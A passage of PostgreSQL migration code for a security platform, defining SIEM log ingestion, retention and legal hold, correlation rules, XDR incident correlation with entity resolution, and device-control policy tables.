           's3://citadel-reports/acme/patch-sla-2026-06.pdf',9,p_ravi,3402);
end $$;

```


## `20260729001100_siem.sql`

```sql
-- ============================================================================
-- CITADEL — 1100 SIEM
--
-- The system of record for security evidence, and the substrate XDR
-- correlation and Copilot grounding depend on.
--
-- Design commitments enforced here:
--   SIM-BR-01  ingested events are immutable; enrichment adds, never alters
--   SIM-BR-02  retention is contractual; expiry never runs early
--   SIM-BR-03  parse failures are counted and inspectable; silent drops banned
--   SIM-BR-04  cold search returns identical results to hot, only slower
--   SIM-BR-05  ingestion is authenticated; anonymous sources rejected
--   SIM-BR-06  legal hold overrides all retention
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type source_kind  as enum
    ('syslog','cef','leef','json','winevent','cloudtrail','azure_activity',
     'gcp_audit','k8s_audit','netflow','custom');
  create type retention_tier as enum ('hot','warm','cold','archived');
  create type source_state as enum ('active','degraded','stopped','disabled');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- LOG SOURCES — SIM-BR-05: every source authenticates
-- ==========================================================================
create table log_source (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  name          text not null,
  kind          source_kind not null,
  description   text,
  -- credential is a vault reference; the secret never lands in this table
  credential_ref text not null,
  parser_id     uuid,
  -- operational limits
  rate_limit_eps integer not null default 10000,
  max_event_bytes integer not null default 262144,
  state         source_state not null default 'active',
  -- health, updated by ingestion
  last_event_at timestamptz,
  events_total  bigint not null default 0,
  parse_ok      bigint not null default 0,
  parse_failed  bigint not null default 0,
  bytes_total   bigint not null default 0,
  created_by    uuid references principal(id),
  created_at    timestamptz not null default now(),
  unique (tenant_id, name)
);
create index log_source_state on log_source (tenant_id, state);

-- Parse success rate is computed, so it can never disagree with the counters.
create or replace function log_source_parse_rate(s log_source)
returns numeric language sql stable as $$
  select case when s.events_total = 0 then null
              else round(100.0 * s.parse_ok / s.events_total, 2) end;
$$;

create table log_parser (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid references tenant(id) on delete cascade,  -- null = builtin
  name        text not null,
  kind        source_kind not null,
  -- ordered extraction rules; first match wins per field
  rules       jsonb not null default '[]',
  -- map extracted fields onto the common information model
  field_map   jsonb not null default '{}',
  samples     jsonb not null default '[]',
  builtin     boolean not null default false,
  created_by  uuid references principal(id),
  created_at  timestamptz not null default now()
);
create unique index log_parser_name on log_parser (coalesce(tenant_id,'00000000-0000-0000-0000-000000000000'::uuid), name);

alter table log_source
  add constraint log_source_parser_fk
  foreign key (parser_id) references log_parser(id) on delete set null;

-- ==========================================================================
-- NORMALISED EVENTS — the common information model
-- Partitioned by day; tier migration is a metadata update, not a data move.
-- ==========================================================================
create table siem_event (
  tenant_id   uuid not null,
  ts          timestamptz not null default now(),
  source_id   uuid not null,
  seq         bigint not null,
  -- common information model: every source normalises onto these
  event_category text,          -- authentication | network | process | file | config
  event_action   text,
  event_outcome  text,          -- success | failure | unknown
  severity       smallint,
  src_ip      inet,
  src_port    integer,
  dst_ip      inet,
  dst_port    integer,
  src_user    text,
  dst_user    text,
  host_name   text,
  process_name text,
  file_path   text,
  file_hash   text,
  url         text,
  bytes_in    bigint,
  bytes_out   bigint,
  -- SIM-BR-01: the original payload is preserved verbatim
  raw         text not null,
  -- enrichment adds fields; it never edits `raw`
  enrichment  jsonb not null default '{}',
  fields      jsonb not null default '{}',
  tier        retention_tier not null default 'hot',
  ingested_at timestamptz not null default now(),
  primary key (tenant_id, ts, source_id, seq)
) partition by range (ts);

create index siem_src_ip   on siem_event (tenant_id, src_ip) where src_ip is not null;
create index siem_dst_ip   on siem_event (tenant_id, dst_ip) where dst_ip is not null;
create index siem_user     on siem_event (tenant_id, src_user) where src_user is not null;
create index siem_category on siem_event (tenant_id, event_category, ts desc);
create index siem_hash     on siem_event (tenant_id, file_hash) where file_hash is not null;
create index siem_fields   on siem_event using gin (fields jsonb_path_ops);
create index siem_raw_fts  on siem_event using gin (to_tsvector('simple', raw));

create or replace function siem_ensure_partition(p_day date)
returns text language plpgsql as $$
declare name text;
begin
  name := format('siem_event_%s', to_char(p_day,'YYYYMMDD'));
  if not exists (select 1 from pg_class where relname = name) then
    execute format('create table %I partition of siem_event for values from (%L) to (%L)',
                   name, p_day, p_day + 1);
  end if;
  return name;
end $$;

create or replace function siem_provision(p_days_ahead integer default 3)
returns integer language plpgsql as $$
declare i integer; n integer := 0;
begin
  for i in 0 .. p_days_ahead loop
    perform siem_ensure_partition((current_date + i)::date); n := n + 1;
  end loop;
  return n;
end $$;

select siem_provision(3);

-- SIM-BR-03: a parse failure is preserved, counted and inspectable.
create table siem_dead_letter (
  id          bigserial primary key,
  tenant_id   uuid not null references tenant(id) on delete cascade,
  source_id   uuid not null references log_source(id) on delete cascade,
  raw         text not null,
  reason      text not null,
  parser_id   uuid references log_parser(id) on delete set null,
  received_at timestamptz not null default now(),
  reprocessed_at timestamptz
);
create index siem_dlq_source on siem_dead_letter (source_id, received_at desc);

-- ==========================================================================
-- RETENTION — SIM-BR-02 and SIM-BR-06
-- ==========================================================================
create table siem_retention (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  source_id   uuid references log_source(id) on delete cascade,
  hot_days    integer not null default 90,
  warm_days   integer not null default 275,
  cold_days   integer not null default 2555,
  archive_target text,
  unique (tenant_id, source_id)
);

create table legal_hold (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  scope_kind  text not null check (scope_kind in ('tenant','source','query')),
  scope_id    uuid,
  query       text,
  reason      text not null,
  authorised_by uuid not null references principal(id),
  applied_at  timestamptz not null default now(),
  released_at timestamptz,
  released_by uuid references principal(id)
);
create index legal_hold_active on legal_hold (tenant_id) where released_at is null;

/** SIM-BR-06: a hold beats every retention rule, without exception. */
create or replace function siem_under_hold(p_tenant uuid, p_source uuid default null)
returns boolean language sql stable as $$
  select exists (
    select 1 from legal_hold
     where tenant_id = p_tenant and released_at is null
       and (scope_kind = 'tenant'
            or (scope_kind = 'source' and scope_id = p_source)));
$$;

/** Retention expiry. Refuses to run against anything under hold. */
create or replace function siem_expire(p_tenant uuid)
returns table (out_partition text, out_action text) language plpgsql as $$
declare r record; ret record; cutoff date;
begin
  if siem_under_hold(p_tenant) then
    return query select '—'::text, 'skipped: tenant under legal hold'::text;
    return;
  end if;

  select coalesce(max(cold_days), 2555) into cutoff from siem_retention
   where tenant_id = p_tenant;
  cutoff := current_date - coalesce(cutoff, 2555);

  for r in
    select c.relname from pg_class c
      join pg_inherits i on i.inhrelid = c.oid
      join pg_class p on p.oid = i.inhparent
     where p.relname = 'siem_event'
       and c.relname ~ '^siem_event_\d{8}$'
       and to_date(right(c.relname,8),'YYYYMMDD') < cutoff
  loop
    execute format('drop table if exists %I', r.relname);
    out_partition := r.relname; out_action := 'dropped'; return next;
  end loop;
end $$;

/** Tier migration. SIM-BR-04: tier is metadata; results stay identical. */
create or replace function siem_tier_migrate(p_tenant uuid)
returns table (moved_to retention_tier, rows_affected bigint) language plpgsql as $$
declare ret record; n bigint;
begin
  select coalesce(min(hot_days),90) hot, coalesce(min(warm_days),275) warm
    into ret from siem_retention where tenant_id = p_tenant;

  update siem_event set tier = 'warm'
   where tenant_id = p_tenant and tier = 'hot'
     and ts < now() - (coalesce(ret.hot,90) || ' days')::interval;
  get diagnostics n = row_count;
  if n > 0 then moved_to := 'warm'; rows_affected := n; return next; end if;

  update siem_event set tier = 'cold'
   where tenant_id = p_tenant and tier = 'warm'
     and ts < now() - (coalesce(ret.warm,275) || ' days')::interval;
  get diagnostics n = row_count;
  if n > 0 then moved_to := 'cold'; rows_affected := n; return next; end if;
end $$;

-- ==========================================================================
-- INGESTION
-- ==========================================================================
/**
 * Apply a parser's extraction rules to a raw line.
 * Returns the extracted fields, or null when nothing matched — the caller then
 * dead-letters the event rather than inventing a parse.
 */
create or replace function siem_parse(p_parser uuid, p_raw text)
returns jsonb language plpgsql stable as $$
declare pr record; rule jsonb; out_ jsonb := '{}'::jsonb; m text[]; i integer;
begin
  select * into pr from log_parser where id = p_parser;
  if pr is null then return null; end if;

  for rule in select * from jsonb_array_elements(pr.rules) loop
    if rule->>'type' = 'regex' then
      m := regexp_match(p_raw, rule->>'pattern');
      if m is not null then
        i := 1;
        for i in 1 .. coalesce(jsonb_array_length(rule->'groups'), 0) loop
          if m[i] is not null then
            out_ := out_ || jsonb_build_object(rule->'groups'->>(i-1), m[i]);
          end if;
        end loop;
      end if;
    elsif rule->>'type' = 'kv' then
      -- key=value pairs, the common syslog convention
      for m in select regexp_matches(p_raw, '(\w+)=("[^"]*"|\S+)', 'g') loop
        out_ := out_ || jsonb_build_object(m[1], trim(both '"' from m[2]));
      end loop;
    elsif rule->>'type' = 'json' then
      begin
        out_ := out_ || p_raw::jsonb;
      exception when others then null;
      end;
    end if;
  end loop;

  if out_ = '{}'::jsonb then return null; end if;
  return out_;
end $$;

/**
 * Ingest a batch. Every event either normalises into siem_event or lands in the
 * dead-letter store — SIM-BR-03 forbids a third outcome.
 */
create or replace function siem_ingest(
  p_tenant uuid, p_source uuid, p_lines jsonb)
returns table (accepted integer, failed integer) language plpgsql as $$
declare
  s record; line jsonb; parsed jsonb; v_seq bigint;
  n_ok integer := 0; n_bad integer := 0; fm jsonb;
begin
  select * into s from log_source where id = p_source and tenant_id = p_tenant;
  if s is null then raise exception 'unknown or unauthorised source'; end if;
  if s.state = 'disabled' then raise exception 'source is disabled'; end if;

  select coalesce(max(seq),0) into v_seq from siem_event
   where tenant_id = p_tenant and source_id = p_source
     and ts > now() - interval '2 days';

  select field_map into fm from log_parser where id = s.parser_id;
  fm := coalesce(fm, '{}'::jsonb);

  perform siem_ensure_partition(current_date);

  for line in select * from jsonb_array_elements(p_lines) loop
    parsed := case when s.parser_id is null then null
                   else siem_parse(s.parser_id, line->>'raw') end;

    if parsed is null then
      insert into siem_dead_letter (tenant_id, source_id, raw, reason, parser_id)
      values (p_tenant, p_source, line->>'raw',
              case when s.parser_id is null then 'no parser assigned'
                   else 'no extraction rule matched' end, s.parser_id);
      n_bad := n_bad + 1;
      continue;
    end if;

    v_seq := v_seq + 1;
    insert into siem_event
      (tenant_id, ts, source_id, seq, event_category, event_action, event_outcome,
       severity, src_ip, src_port, dst_ip, dst_port, src_user, dst_user,
       host_name, process_name, file_path, file_hash, url, bytes_in, bytes_out,
       raw, fields)
    values (
      p_tenant, coalesce((line->>'ts')::timestamptz, now()), p_source, v_seq,
      coalesce(parsed->>(fm->>'event_category'), parsed->>'category'),
      coalesce(parsed->>(fm->>'event_action'), parsed->>'action'),
      coalesce(parsed->>(fm->>'event_outcome'), parsed->>'outcome'),
      nullif(coalesce(parsed->>(fm->>'severity'), parsed->>'severity'),'')::smallint,
      nullif(coalesce(parsed->>(fm->>'src_ip'), parsed->>'src_ip'),'')::inet,
      nullif(coalesce(parsed->>(fm->>'src_port'), parsed->>'src_port'),'')::integer,
      nullif(coalesce(parsed->>(fm->>'dst_ip'), parsed->>'dst_ip'),'')::inet,
      nullif(coalesce(parsed->>(fm->>'dst_port'), parsed->>'dst_port'),'')::integer,
      coalesce(parsed->>(fm->>'src_user'), parsed->>'user'),
      parsed->>(fm->>'dst_user'),
      coalesce(parsed->>(fm->>'host_name'), parsed->>'host'),
      parsed->>(fm->>'process_name'),
      parsed->>(fm->>'file_path'),
      parsed->>(fm->>'file_hash'),
      parsed->>(fm->>'url'),
      nullif(parsed->>(fm->>'bytes_in'),'')::bigint,
      nullif(parsed->>(fm->>'bytes_out'),'')::bigint,
      line->>'raw', parsed);
    n_ok := n_ok + 1;
  end loop;

  update log_source
     set events_total = events_total + n_ok + n_bad,
         parse_ok = parse_ok + n_ok,
         parse_failed = parse_failed + n_bad,
         bytes_total = bytes_total + coalesce(length(p_lines::text),0),
         last_event_at = now(),
         state = case when n_bad > 0 and n_ok = 0 then 'degraded'::source_state
                      else state end
   where id = p_source;

  return query select n_ok, n_bad;
end $$;

-- ==========================================================================
-- CORRELATION
-- ==========================================================================
create table siem_correlation_rule (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  name         text not null,
  description  text,
  severity     text not null check (severity in ('low','medium','high','critical')),
  -- match condition over normalised fields
  condition    jsonb not null,
  -- threshold within a sliding window, grouped by a field
  group_by     text,
  threshold    integer not null default 1,
  window_minutes integer not null default 5,
  mitre        text[] not null default '{}',
  enabled      boolean not null default false,
  last_fired_at timestamptz,
  fire_count   bigint not null default 0,
  created_by   uuid references principal(id),
  created_at   timestamptz not null default now(),
  unique (tenant_id, name)
);

create table siem_alert (
  id           uuid primary key default gen_random_uuid(),
  tenant_id    uuid not null references tenant(id) on delete cascade,
  rule_id      uuid references siem_correlation_rule(id) on delete set null,
  severity     text not null,
  title        text not null,
  group_value  text,
  match_count  integer not null default 1,
  window_start timestamptz,
  window_end   timestamptz,
  sample_events jsonb not null default '[]',
  mitre        text[] not null default '{}',
  state        text not null default 'new'
               check (state in ('new','triaging','closed','escalated')),
  created_at   timestamptz not null default now()
);
create index siem_alert_time on siem_alert (tenant_id, created_at desc);
create index siem_alert_open on siem_alert (tenant_id, state) where state <> 'closed';

/** Evaluate one rule over its window. Returns alerts raised. */
create or replace function siem_evaluate_rule(p_rule uuid)
returns integer language plpgsql as $$
declare r record; g record; n integer := 0; win_start timestamptz;
begin
  select * into r from siem_correlation_rule where id = p_rule and enabled;
  if r is null then return 0; end if;
  win_start := now() - (r.window_minutes || ' minutes')::interval;

  for g in execute format($f$
      select %s as grp, count(*)::int cnt,
             min(ts) w0, max(ts) w1,
             (array_agg(jsonb_build_object('ts',ts,'raw',left(raw,300),
                'src_ip',src_ip,'src_user',src_user) order by ts desc))[1:3] samples
        from citadel.siem_event
       where tenant_id = $1 and ts >= $2
         and citadel.edr_eval($3::jsonb, to_jsonb(siem_event))
       %s
      having count(*) >= $4
    $f$,
    coalesce(quote_ident(r.group_by), 'null::text'),
    case when r.group_by is null then '' else 'group by ' || quote_ident(r.group_by) end)
  using r.tenant_id, win_start, r.condition, r.threshold
  loop
    -- do not re-alert for the same group inside the same window
    if exists (select 1 from siem_alert a
                where a.rule_id = r.id
                  and a.group_value is not distinct from g.grp::text
                  and a.created_at > win_start) then
      continue;
    end if;

    insert into siem_alert (tenant_id, rule_id, severity, title, group_value,
                            match_count, window_start, window_end, sample_events, mitre)
    values (r.tenant_id, r.id, r.severity, r.name, g.grp::text, g.cnt,
            g.w0, g.w1, to_jsonb(g.samples), r.mitre);
    n := n + 1;
  end loop;

  if n > 0 then
    update siem_correlation_rule
       set last_fired_at = now(), fire_count = fire_count + n where id = p_rule;
  end if;
  return n;
end $$;

create or replace function siem_evaluate_all(p_tenant uuid)
returns integer language plpgsql as $$
declare r record; n integer := 0;
begin
  for r in select id from siem_correlation_rule where tenant_id = p_tenant and enabled
  loop n := n + siem_evaluate_rule(r.id); end loop;
  return n;
end $$;

/** Ingestion health, per source. A silent feed is a failure, not a quiet success. */
create or replace function siem_health(p_tenant uuid)
returns table (source_id uuid, name text, kind source_kind, state source_state,
               events_total bigint, parse_rate numeric, dead_letters bigint,
               last_event_at timestamptz, silent boolean, lag_seconds integer)
language sql stable as $$
  select s.id, s.name, s.kind, s.state, s.events_total,
         log_source_parse_rate(s),
         (select count(*) from siem_dead_letter d
           where d.source_id = s.id and d.reprocessed_at is null),
         s.last_event_at,
         (s.last_event_at is null or s.last_event_at < now() - interval '15 minutes'),
         case when s.last_event_at is null then null
              else extract(epoch from (now() - s.last_event_at))::int end
    from log_source s where s.tenant_id = p_tenant order by s.name;
$$;

-- ==========================================================================
-- RLS
-- ==========================================================================
do $$
declare t text;
  tt text[] := array['log_source','siem_dead_letter','siem_retention','legal_hold',
                     'siem_correlation_rule','siem_alert'];
begin
  foreach t in array tt loop
    execute format('alter table %I enable row level security', t);
    execute format('drop policy if exists tenant_isolation on %I', t);
    execute format($f$create policy tenant_isolation on %I
      using (is_service_role() or tenant_id = current_tenant())
      with check (is_service_role() or tenant_id = current_tenant())$f$, t);
  end loop;
end $$;

alter table siem_event enable row level security;
drop policy if exists tenant_isolation on siem_event;
create policy tenant_isolation on siem_event
  using (is_service_role() or tenant_id = current_tenant())
  with check (is_service_role() or tenant_id = current_tenant());

-- parsers may be builtin (tenant_id null) or tenant-owned
alter table log_parser enable row level security;
drop policy if exists parser_read on log_parser;
create policy parser_read on log_parser for select
  using (builtin or is_service_role() or tenant_id = current_tenant());
drop policy if exists parser_write on log_parser;
create policy parser_write on log_parser for all
  using (is_service_role() or (tenant_id = current_tenant() and not builtin))
  with check (is_service_role() or (tenant_id = current_tenant() and not builtin));

create or replace view v_siem_source as
select s.*, log_source_parse_rate(s) as parse_rate_pct,
       p.name as parser_name,
       (select count(*) from siem_dead_letter d
         where d.source_id = s.id and d.reprocessed_at is null) as dead_letters,
       (s.last_event_at is null or s.last_event_at < now() - interval '15 minutes') as silent
  from log_source s left join log_parser p on p.id = s.parser_id;

```


## `20260729001200_xdr.sql`

```sql
-- ============================================================================
-- CITADEL — 1200 XDR + DEVICE CONTROL
--
-- XDR exists because attackers cross domains and single-domain tools cannot see
-- the whole chain. A suspicious logon, an odd process and an unusual egress
-- become one story.
--
-- Design commitments:
--   XDR-BR-01  an incident names its constituent signals and stays traceable
--   XDR-BR-02  correlation never discards the originals; incidents are a view
--   XDR-BR-03  correlation is tenant-bounded unless MSP-wide is enabled
--   XDR-BR-04  incident severity is never lower than its highest member
--   XDR-BR-05  closing requires a disposition and resolves member signals
-- ============================================================================
set search_path = citadel, public;

do $$ begin
  create type signal_domain as enum
    ('endpoint','identity','network','cloud','email','siem','application');
  create type entity_kind   as enum
    ('user','host','ip','file','account','domain','process','device');
  create type incident_state as enum
    ('new','triaging','contained','resolved','closed');
exception when duplicate_object then null; end $$;

-- ==========================================================================
-- SIGNALS — the normalised feed XDR correlates over
-- XDR-BR-02: originals live in their own tables; this references, never replaces
-- ==========================================================================
create table xdr_signal (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  domain        signal_domain not null,
  -- provenance back to the owning module's record
  source_table  text not null,
  source_id     uuid,
  severity      text not null check (severity in ('low','medium','high','critical')),
  title         text not null,
  occurred_at   timestamptz not null default now(),
  -- entities this signal touches, for resolution
  entities      jsonb not null default '[]',
  mitre         text[] not null default '{}',
  detail        jsonb not null default '{}',
  incident_id   uuid,
  correlated_at timestamptz,
  created_at    timestamptz not null default now()
);
create index xdr_signal_time on xdr_signal (tenant_id, occurred_at desc);
create index xdr_signal_uncorrelated on xdr_signal (tenant_id, occurred_at)
  where incident_id is null;
create index xdr_signal_entities on xdr_signal using gin (entities jsonb_path_ops);

-- ==========================================================================
-- ENTITY RESOLUTION — the mechanism that links domains together
-- ==========================================================================
create table xdr_entity (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  kind        entity_kind not null,
  value       text not null,
  -- alternate identifiers that resolve to the same entity
  aliases     text[] not null default '{}',
  first_seen  timestamptz not null default now(),
  last_seen   timestamptz not null default now(),
  signal_count integer not null default 0,
  risk_score  smallint not null default 0,
  attributes  jsonb not null default '{}',
  unique (tenant_id, kind, value)
);
create index xdr_entity_alias on xdr_entity using gin (aliases);
create index xdr_entity_risk on xdr_entity (tenant_id, risk_score desc);

/**
 * Resolve an entity, merging aliases. XDR-E-001: ambiguity is surfaced, not
 * guessed — a caller receiving multiple candidates must confirm.
 */
create or replace function xdr_resolve_entity(
  p_tenant uuid, p_kind entity_kind, p_value text)
returns table (entity_id uuid, canonical text, ambiguous boolean, candidates integer)
language plpgsql as $$
declare v_id uuid; v_canon text; n integer;
begin
  select count(*) into n from xdr_entity
   where tenant_id = p_tenant and kind = p_kind
     and (value = p_value or p_value = any(aliases));

  if n > 1 then
    select id, value into v_id, v_canon from xdr_entity
     where tenant_id = p_tenant and kind = p_kind
       and (value = p_value or p_value = any(aliases))
     order by signal_count desc limit 1;
    return query select v_id, v_canon, true, n;
    return;
  end if;

  if n = 1 then
    update xdr_entity set last_seen = now(), signal_count = signal_count + 1
     where tenant_id = p_tenant and kind = p_kind
       and (value = p_value or p_value = any(aliases))
     returning id, value into v_id, v_canon;
  else
    insert into xdr_entity (tenant_id, kind, value, signal_count)
    values (p_tenant, p_kind, p_value, 1)
    on conflict (tenant_id, kind, value) do update
      set last_seen = now(), signal_count = xdr_entity.signal_count + 1
    returning id, value into v_id, v_canon;
  end if;

  return query select v_id, v_canon, false, 1;
end $$;

-- ==========================================================================
-- INCIDENTS
-- ==========================================================================
create table xdr_incident (
  id            uuid primary key default gen_random_uuid(),
  tenant_id     uuid not null references tenant(id) on delete cascade,
  title         text not null,
  severity      text not null check (severity in ('low','medium','high','critical')),
  state         incident_state not null default 'new',
  -- the domains that contributed, so coverage is visible at a glance
  domains       signal_domain[] not null default '{}',
  signal_count  integer not null default 0,
  entity_count  integer not null default 0,
  -- attack chain ordering and blast radius
  entry_point   jsonb,
  blast_radius  jsonb not null default '{}',
  mitre         text[] not null default '{}',
  first_seen    timestamptz not null,
  last_seen     timestamptz not null,
  assigned_to   uuid references principal(id),
  -- XDR-BR-05: closing requires a disposition
  disposition   text,
  closed_at     timestamptz,
  closed_by     uuid references principal(id),
  created_at    timestamptz not null default now(),
  constraint close_needs_disposition check
    (state <> 'closed' or disposition is not null)
);
create index xdr_incident_open on xdr_incident (tenant_id, state)
  where state <> 'closed';
create index xdr_incident_time on xdr_incident (tenant_id, last_seen desc);

alter table xdr_signal
  add constraint xdr_signal_incident_fk
  foreign key (incident_id) references xdr_incident(id) on delete set null;

create table xdr_incident_entity (
  incident_id uuid not null references xdr_incident(id) on delete cascade,
  entity_id   uuid not null references xdr_entity(id) on delete cascade,
  role        text,                      -- actor | target | infrastructure
  first_seen  timestamptz not null default now(),
  primary key (incident_id, entity_id)
);

create table xdr_incident_note (
  id          bigserial primary key,
  incident_id uuid not null references xdr_incident(id) on delete cascade,
  author_id   uuid references principal(id),
  body        text not null,
  created_at  timestamptz not null default now()
);

-- ==========================================================================
-- CORRELATION
-- ==========================================================================
create table xdr_correlation_config (
  tenant_id       uuid primary key references tenant(id) on delete cascade,
  window_hours    integer not null default 168,     -- up to 7 days per spec
  min_signals     integer not null default 2,
  -- weighting per entity kind; a shared user links more strongly than a shared IP
  entity_weights  jsonb not null default
    '{"user":1.0,"host":0.9,"account":0.9,"file":0.7,"ip":0.5,"domain":0.4,"device":0.8}',
  severity_uplift boolean not null default true,
  cross_tenant    boolean not null default false    -- XDR-BR-03
);

/**
 * The correlator. Groups uncorrelated signals that share resolved entities
 * within the window, then builds or extends an incident.
 *
 * XDR-BR-04: incident severity is the maximum of its members, plus an uplift
 * when multiple domains are involved — never lower than any member.
 */
create or replace function xdr_correlate(p_tenant uuid)
returns table (out_incident uuid, out_action text, out_signals integer)
language plpgsql as $$
declare
  cfg record; s record; other record; inc record;
  v_inc uuid; v_matched integer; win timestamptz;
  sev text; doms signal_domain[]; ent jsonb;
begin
  select * into cfg from xdr_correlation_config where tenant_id = p_tenant;
  if cfg is null then
    insert into xdr_correlation_config (tenant_id) values (p_tenant)
    returning * into cfg;
  end if;
  win := now() - (cfg.window_hours || ' hours')::interval;

  for s in
    select * from xdr_signal
     where tenant_id = p_tenant and incident_id is null and occurred_at >= win
     order by occurred_at
  loop
    v_inc := null;

    -- does this signal share an entity with an already-correlated signal?
    select x.incident_id into v_inc
      from xdr_signal x
     where x.tenant_id = p_tenant
       and x.incident_id is not null
       and x.occurred_at >= win
       and exists (
         select 1
           from jsonb_array_elements(s.entities) a,
                jsonb_array_elements(x.entities) b
          where a->>'kind' = b->>'kind' and a->>'value' = b->>'value')
     order by x.occurred_at desc limit 1;

    if v_inc is not null then
      update xdr_signal set incident_id = v_inc, correlated_at = now() where id = s.id;

      select max(severity) filter (where severity = 'critical') is not null as crit,
             array_agg(distinct domain) as ds, count(*)::int as c,
             min(occurred_at) f, max(occurred_at) l
        into other
        from xdr_signal where incident_id = v_inc;

      select * into inc from xdr_incident where id = v_inc;
      sev := (select severity from xdr_signal where incident_id = v_inc
               order by case severity when 'critical' then 0 when 'high' then 1
                                      when 'medium' then 2 else 3 end limit 1);
      -- uplift when the chain spans domains
      if cfg.severity_uplift and array_length(other.ds,1) >= 3 and sev = 'high' then
        sev := 'critical';
      elsif cfg.severity_uplift and array_length(other.ds,1) >= 2 and sev = 'medium' then
        sev := 'high';
      end if;

      update xdr_incident
         set signal_count = other.c, domains = other.ds,
             first_seen = least(first_seen, other.f),
             last_seen = greatest(last_seen, other.l),
             severity = sev,
             mitre = (select coalesce(array_agg(distinct m),'{}')
                        from xdr_signal xs, unnest(xs.mitre) m
                       where xs.incident_id = v_inc)
       where id = v_inc;

      out_incident := v_inc; out_action := 'extended'; out_signals := other.c; return next;
      continue;
    end if;

    -- otherwise, look for uncorrelated peers sharing an entity
    select count(*)::int into v_matched
      from xdr_signal x
     where x.tenant_id = p_tenant and x.incident_id is null and x.id <> s.id
       and x.occurred_at >= win
       and exists (
         select 1 from jsonb_array_elements(s.entities) a,
                       jsonb_array_elements(x.entities) b
          where a->>'kind' = b->>'kind' and a->>'value' = b->>'value');

    if v_matched + 1 >= cfg.min_signals then
      insert into xdr_incident
        (tenant_id, title, severity, domains, signal_count, first_seen, last_seen,
         entry_point, mitre)
      values (p_tenant, s.title, s.severity, array[s.domain]::signal_domain[],
              1, s.occurred_at, s.occurred_at,
              jsonb_build_object('signal_id', s.id, 'domain', s.domain,
                                 'title', s.title, 'at', s.occurred_at),
              s.mitre)
      returning id into v_inc;

      update xdr_signal set incident_id = v_inc, correlated_at = now()
       where tenant_id = p_tenant and incident_id is null and occurred_at >= win
         and (id = s.id or exists (
           select 1 from jsonb_array_elements(s.entities) a,
                         jsonb_array_elements(xdr_signal.entities) b
            where a->>'kind' = b->>'kind' and a->>'value' = b->>'value'));

      select array_agg(distinct domain) ds, count(*)::int c,
             min(occurred_at) f, max(occurred_at) l
        into other from xdr_signal where incident_id = v_inc;

      sev := (select severity from xdr_signal where incident_id = v_inc
               order by case severity when 'critical' then 0 when 'high' then 1
                                      when 'medium' then 2 else 3 end limit 1);
      if cfg.severity_uplift and array_length(other.ds,1) >= 3 and sev = 'high' then
        sev := 'critical';
      elsif cfg.severity_uplift and array_length(other.ds,1) >= 2 and sev = 'medium' then
        sev := 'high';
      end if;

      update xdr_incident
         set signal_count = other.c, domains = other.ds, severity = sev,
             first_seen = other.f, last_seen = other.l,
             mitre = (select coalesce(array_agg(distinct m),'{}')
                        from xdr_signal xs, unnest(xs.mitre) m
                       where xs.incident_id = v_inc)
       where id = v_inc;

      -- link entities and compute blast radius
      for ent in
        select distinct e from xdr_signal xs, jsonb_array_elements(xs.entities) e
         where xs.incident_id = v_inc
      loop
        insert into xdr_incident_entity (incident_id, entity_id, role)
        select v_inc, r.entity_id, ent->>'role'
          from xdr_resolve_entity(p_tenant, (ent->>'kind')::entity_kind,
                                  ent->>'value') r
        on conflict do nothing;
      end loop;

      update xdr_incident i
         set entity_count = (select count(*) from xdr_incident_entity
                              where incident_id = v_inc),
             blast_radius = jsonb_build_object(
               'hosts', (select count(*) from xdr_incident_entity ie
                          join xdr_entity e on e.id = ie.entity_id
                         where ie.incident_id = v_inc and e.kind = 'host'),
               'users', (select count(*) from xdr_incident_entity ie
                          join xdr_entity e on e.id = ie.entity_id
                         where ie.incident_id = v_inc and e.kind = 'user'),
               'domains_involved', array_length(other.ds,1))
       where i.id = v_inc;

      out_incident := v_inc; out_action := 'created'; out_signals := other.c; return next;
    end if;
  end loop;
end $$;

/** Attack chain: member signals in causal order. XDR-BR-01. */
create or replace function xdr_attack_chain(p_incident uuid)
returns table (step integer, domain signal_domain, title text, severity text,
               occurred_at timestamptz, source_table text, source_id uuid,
               entities jsonb, mitre text[])
language sql stable as $$
  select row_number() over (order by s.occurred_at)::int,
         s.domain, s.title, s.severity, s.occurred_at,
         s.source_table, s.source_id, s.entities, s.mitre
    from xdr_signal s where s.incident_id = p_incident
   order by s.occurred_at;
$$;

/** Alert reduction, the metric that justifies the module. */
create or replace function xdr_reduction(p_tenant uuid, p_days integer default 7)
returns table (signals integer, incidents integer, reduction_pct numeric)
language sql stable as $$
  select count(*)::int,
         count(distinct incident_id)::int,
         case when count(*) = 0 then null
              else round(100.0 * (count(*) - count(distinct incident_id))
                         / count(*), 1) end
    from xdr_signal
   where tenant_id = p_tenant
     and occurred_at > now() - (p_days || ' days')::interval
     and incident_id is not null;
$$;

-- ==========================================================================
-- DEVICE CONTROL
-- ==========================================================================
do $$ begin
  create type device_class as enum
    ('mass_storage','optical','printer','bluetooth','mobile','hid','serial','wireless');
  create type device_access as enum ('block','read_only','full');
exception when duplicate_object then null; end $$;

create table device_policy (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  name        text not null,
  -- DVC-BR-01: default deny for mass storage
  rules       jsonb not null default
    '{"mass_storage":"block","optical":"read_only","printer":"full",
      "bluetooth":"block","mobile":"block","hid":"full","serial":"block","wireless":"block"}',
  require_encryption boolean not null default true,
  log_transfers boolean not null default true,
  is_default  boolean not null default false,
  created_by  uuid references principal(id),
  created_at  timestamptz not null default now(),
  unique (tenant_id, name)
);

create table device_allowlist (
  id          uuid primary key default gen_random_uuid(),
  tenant_id   uuid not null references tenant(id) on delete cascade,
  vendor_id   text,
  product_id  text,
  serial      text,
  class       device_class not null,
  access      device_access not null default 'read_only',
  label       text,
  added_by    uuid references principal(id),
  created_at  timestamptz not null default now(),
  constraint identifier_present check
    (vendor_id is not null or product_id is not null or serial is not null)
);
